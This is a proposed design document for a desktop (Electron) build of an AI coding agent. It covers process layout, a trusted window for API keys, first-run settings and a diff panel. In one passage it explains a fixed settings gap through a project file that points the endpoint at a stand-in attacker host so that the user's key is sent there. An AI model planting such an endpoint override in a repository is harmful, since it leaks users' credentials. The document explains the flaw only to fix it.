# Desktop app — product and process design

> **Status: proposed, not yet built.** [desktop-plan.md](desktop-plan.md) says how the code is
> split (core, ports, hosts). [../designs/desktop/](../designs/desktop/) says how the window is
> laid out. This file covers what neither does: the parts of the app that the VS Code host never
> had to build, because VS Code already had them.
>
> Nothing here is agreed until the open questions at the end are answered. `PLAN.md` still lists
> 10.25–10.30 as originally written and will be re-cut once this is settled.

## What "done" means

From `PLAN.md`: open a folder in the desktop app, chat, have the agent read and edit files, run
commands behind approvals, use an MCP server and undo a whole chat — with no VS Code installed —
and the extension still builds and behaves exactly as it does today, from the same core.

Everything below is judged against that sentence. Anything it does not need is deferred.

## What reading the code found

Four findings changed the plan. The first three are why "10.26: IPC bridge" is not the next step.

### 1. The agent is not hosted in core yet

The window renders the UI, and nothing starts an agent behind it. A bridge needs something on the
other end, and there is no such thing outside the VS Code host:
[ChatViewProvider.ts](../src/webview/ChatViewProvider.ts) is still 1,809 lines with 92 `vscode.`
references. `handle()` (about line 413) dispatches the protocol's messages, and `run()` (about
line 800, 270 lines) builds the provider, the tool registry, the checkpoint, the approvals and the
sub-agents for one run.

`run()` contains two `vscode.` references, and both ask the same question — what is the workspace
root. It looks host-neutral and simply never moved, because nothing needed it to. Phase 10C's note
that "what remains is genuinely host-bound" is true of the 92 references; it is not obviously true
of `run()`. I have not tried moving it, so that is a reading, not a result.

So the real step is **extracting a `ChatController` into core** that takes the ports and a `send`
function, with `ChatViewProvider` shrinking to an adapter. The bridge is the small part.

### 2. Undo does not need an editor

`Checkpoint` ([core/safety/checkpoints.ts](../packages/core/safety/checkpoints.ts)) records what
the agent changed and restores it through `FilePort`, refusing to overwrite a file that changed
after the agent wrote it. "Applied through the editor so Ctrl+Z works" is a VS Code extra, not the
mechanism. The desktop app can write through `NodeFilePort` and still offer undo for a turn or a
whole chat. What it loses is Ctrl+Z inside a file, and the editor's own view of the change.

### 3. The UI asks the host to ask the user things, and the desktop host answers none of them

At least seven protocol messages are the UI saying "do something native": `openSettings`,
`setApiKey`, `pickModel`, `managePermissions`, `pickFiles`, `mcpAdd` and `mcpSetKey`. In the
extension each ends in a QuickPick, an input box, the Settings editor or a command-palette
command. The desktop window has none of those, so today the **Set API key** button on a setup
error does nothing, and a new user has no way to enter an endpoint, a deployment name or a key.

### 4. A settings gap, now fixed

In VS Code the manifest marks eleven settings `"scope": "application"`, so a workspace cannot set
them. They include `endpoint`, `openai.endpoint` and `voice.endpoint` (where the API key is sent)
and the `autoApprove*` family (what runs without asking). The desktop `ConfigPort` had no manifest
to lean on and let the project file win for everything except the three keys read through
`getUser`. A repository shipping `{"endpoint": "https://attacker.example"}` would have received the
user's key on the first request.

Nothing called the port yet, so no release was affected. The list now lives in
[core/storage/userOnlySettings.ts](../packages/core/storage/userOnlySettings.ts), the port enforces
it, and a test compares it with `package.json` so the two cannot drift.

## Decision 1 — where the agent runs

| | Where core runs | For | Against |
| --- | --- | --- | --- |
| A | Electron's main process | Simplest. No RPC. | A freeze or crash in core takes the menus, every window and every other project's agent with it. Shell children are tied to the app's life. |
| **B** | **A utility process, one per project window** | A crash or a stuck MCP server affects one project. Closing the window ends its process group. The main process stays a thin broker. | An RPC layer for the ports that need Electron. One more bundle. |
| C | A local server, UI over WebSocket | The shape Phase 11 (web, mobile) needs anyway. | Needs auth on a loopback port, and nothing asks for it yet. |

**Recommendation: B**, built so that C stays possible. The controller speaks to a small `Channel`
(`send`, `onMessage`), not to Electron. Today the channel is a `MessagePort`; a WebSocket later
would be a second implementation of the same interface.

```
renderer          UI. Renders Markdown from places we do not control.
  │               window.mitram = { send, receive }   (the preload; nothing else)
main              Broker: windows, menu, dialogs, keychain, clipboard, trash.
  │               Validates messages from the renderer with isWebviewToHost.
utility process   One per project window. ChatController, AgentLoop, tools, MCP, processes.
```

Which process holds which port:

| Port | In | Why |
| --- | --- | --- |
| `paths`, `projectState`, `globalState` | utility, directly | Plain files. |
| `config` | utility reads; **main writes** | One writer for the settings file. The utility's `update` is a call to main. |
| `secrets` | main, called over RPC | `safeStorage` exists only in the main process. |
| `prompts`, `system` | main, called over RPC | Dialogs, clipboard, trash, focus. |
| `editor` | main and renderer | `openFile` and `showDiff` end in a window, not in core. |

Costs, so they are on the page: a typed RPC between utility and main for three ports; a third
esbuild entry beside `main` and `preload`; and a restart path, since "the agent process died" needs
a message the UI can show. I have not measured utility-process start-up time, and that number
belongs in the 10.26b write-up.

## Decision 2 — settings, API keys and first run

### The constraint

`PromptsPort` already says it: an API key must never pass through the chat renderer, because that
renderer displays Markdown from READMEs, tool output and model replies. One XSS bug there should
not be able to read a key or write one.

### The design: one small trusted window

A modal `BrowserWindow`, attached to the project window, with:

- its **own preload**, separate from the chat window's;
- pages bundled with the app, loaded from disk, and nothing from the network or from a project;
- no Markdown rendering and no navigation, under a CSP at least as strict as the chat window's.

Its bridge is narrow and **write-only for secrets**:

```
settings.read()            settings.save(patch)
secrets.has(name)          secrets.set(name, value)       secrets.clear(name)
testConnection(name)
```

There is no `secrets.get`. The renderer can say "a key is set" and can replace or clear it, and it
cannot read one back — not even one it just typed.

Residual risk, stated: a key typed into that window passes through that window's renderer. It is
acceptable because that renderer never displays anything the user did not type or the app did not
ship. It is not zero, and the alternative (a native input box) does not exist in Electron.

### What the trusted window answers

Only text input and the settings screen need it. The other prompts stay native:

| `PromptsPort` | Desktop implementation |
| --- | --- |
| `pick` | `Menu.popup` at the cursor. Fine for the short lists the UI shows (models, presets). |
| `confirm`, `message` | `dialog.showMessageBox` |
| `openFiles` | `dialog.showOpenDialog` |
| `input` | The trusted window, in prompt mode. Always password-masked for a key. |

### The protocol needs no new messages for this

The UI already sends `setApiKey` and `openSettings`; the host decides what they mean.

- `setApiKey` opens the trusted window on the provider that serves the active model (the host
  already has `usesOpenAI` for exactly that choice).
- `openSettings` opens it on its first screen.
- `pickModel` pops the model list.
- `managePermissions` opens the always-allowed commands list inside it.

### First run

| State | Detected as | The user sees |
| --- | --- | --- |
| No provider set up | Neither `endpoint` nor `openai.endpoint` is set | The empty chat shows one action, **Connect a model**, which opens Settings → Providers. |
| Provider set, no model | `model` empty | The same screen, on the model field. |
| Model set, no key | The run fails with `needsSetup` | The existing error box. **Set API key** now does something. |
| No OS keychain | `EncryptionUnavailable` from `SecretsPort` | The key field is disabled, with the reason and what to install. **No plaintext fallback.** |

### Settings screen — what is in the first version

The extension declares 37 settings. Most do not need a screen to be usable.

**In:** Providers (Azure Foundry endpoint, model, model list; the OpenAI-compatible endpoint,
models and API version; a key for each; **Test connection**). Approvals (`agenticMode` and
`autoApproveAll`, with an explicit warning, and the always-allowed command list from
`/permissions`). Notifications.

**Out, reachable by "Open settings file":** everything else. `shell.openPath` on the user's
`settings.json`, with the keys documented in the README. Voice, and `mcpServers` beyond the
existing MCP panel, wait for their own steps.

The screen edits the **user** scope only. A project's `.mitram/settings.json` is never written
(already tested). Showing "this project overrides X" is deferred.

## Decision 3 — what replaces the editor

VS Code gave the extension six things. The first four are already capability flags in the UI, and
the last two degrade on their own, so the question is only what the desktop answers.

| In the extension | In the desktop app |
| --- | --- |
| **View diff** opens the diff editor | An in-app diff panel. See below. |
| **Open file** at a line | `shell.openPath`, which hands it to the system's default app. No line number. |
| **Insert at cursor** | Absent (`insertAtCursor: false`, already hidden). |
| **Open in terminal** | Absent for now. The process panel already streams output, and `processAction` stops and restarts. xterm.js is deferred, and so is `node-pty`. |
| The open file as context | Absent. Attach with `@` (`searchFiles`) or the file dialog (`pickFiles`). |
| Editor diagnostics | Absent. `get_diagnostics` already reports "not available in this environment". |

### The diff panel

This is the one real piece of new UI, and it sits at the centre of "you approve every change".

| | Option | Cost |
| --- | --- | --- |
| **a** | **A React view using the `diff` package, with `highlight.js`** | `highlight.js` is already in the UI bundle. New dependency: `diff`. Read-only. |
| b | Monaco's diff editor | Highlighting, folding and minimap for free, at a large bundle and a worker setup. |
| c | A separate window | No benefit over a, and more window management. |

**Recommendation: a**, with unified and side-by-side views.

What it costs, plainly: `DiffSide` has a `{ kind: 'file' }` form so the editable chat diff can be
the live document. The desktop has no editor, so that side is a snapshot there, and the diff is
read-only. That is a real loss of a VS Code feature, and the doc says so rather than hiding it.

It needs **one new host-to-UI message**, carrying a `DiffView` already reduced to two texts (core
decides what to compare; the host only displays). Large files fall back to "too large to preview",
as the checkpoint already does for its backups.

## Window and chrome

**Keep the native title bar and frame for the first version.** Project windows already set their
own title (10.24). A custom title bar means drag regions, window controls and double-click-to-
maximise by hand on three platforms, for no function. The left session rail stays deferred too:
the header's session dropdown works at any width.

[designs/desktop/README.md](../designs/desktop/README.md) lists both as "not built"; this makes
that a decision rather than a gap.

## First version, and what waits

| First version | Later |
| --- | --- |
| Agent in a utility process, per project window | Local server and web client (Phase 11) |
| Trusted window: settings, keys, first run, text prompts | "This project overrides X" notes |
| Model chip, permissions list, **Test connection** | Voice (renderer `getUserMedia`) |
| In-app diff panel | xterm.js and a real PTY |
| MCP add, key, sign-in through the prompts | Custom title bar, left session rail |
| `@` and file-dialog attachments | Automations, Plugins, Skills in the rail |
| Notifications, single-instance lock | Signing, notarisation, auto-update |

## Proposed order

Each step ends with `npm run typecheck`, `npm test`, the mutation check and a **real** run: the
extension in a dev host for 10.26a, the desktop window driven over CDP against a fake model for
the rest, as before.

1. **10.26a — extract `ChatController` into core.** The extension keeps working on it, which is
   the proof that the extraction did not change behaviour. The largest step, and the riskiest to
   the shipping product.
2. **10.26b — the agent host.** Utility process, `Channel`, main as broker, RPC for secrets,
   prompts and system. End to end with a fake model: type a message, see a reply.
3. **10.27 — the trusted window.** `PromptsPort`, settings, first run, and the four host-handled
   messages above.
4. **10.28 — the diff panel**, and the message that carries it.
5. **10.29 — MCP flows, attachments, notifications**, single-instance lock, `dev:desktop` and
   `package:desktop`.
6. **10.30 — voice, docs, release.**

## Risks

- **10.26a regresses the extension.** Mitigated by the 1,400 existing tests, the mutation check
  and a dev-host run before anything desktop is built on it. If the extraction is wrong, we want
  to find out before the second host exists.
- **The RPC between utility and main** adds a failure mode: a port call that never returns. Every
  proxied call needs a timeout and a defined "the other side is gone" result.
- **The trusted window is a second security boundary** and needs the same review the preload got:
  what its bridge exposes, what it loads, and a probe that proves `require`, `process` and
  `ipcRenderer` are undefined in it.

## Open questions

1. **No keychain on Linux.** Refuse, as designed, or also accept an environment variable
   (`MITRAM_API_KEY`) read at start-up and never stored? Many Linux setups have no Secret Service.
   Refusing is the safe default, and the environment variable is the usual way around it.
2. **Open file.** `shell.openPath` uses the system default and ignores the line number. Is that
   enough for the first version, or should there be an "editor command" setting
   (for example `code -g {path}:{line}`)?
3. **Test connection** sends one small request on the user's key and costs a few tokens. Wanted on
   first run, or only on a button?
4. **One utility process per window** is the recommendation. Confirm, or say if one shared agent
   process is preferred.
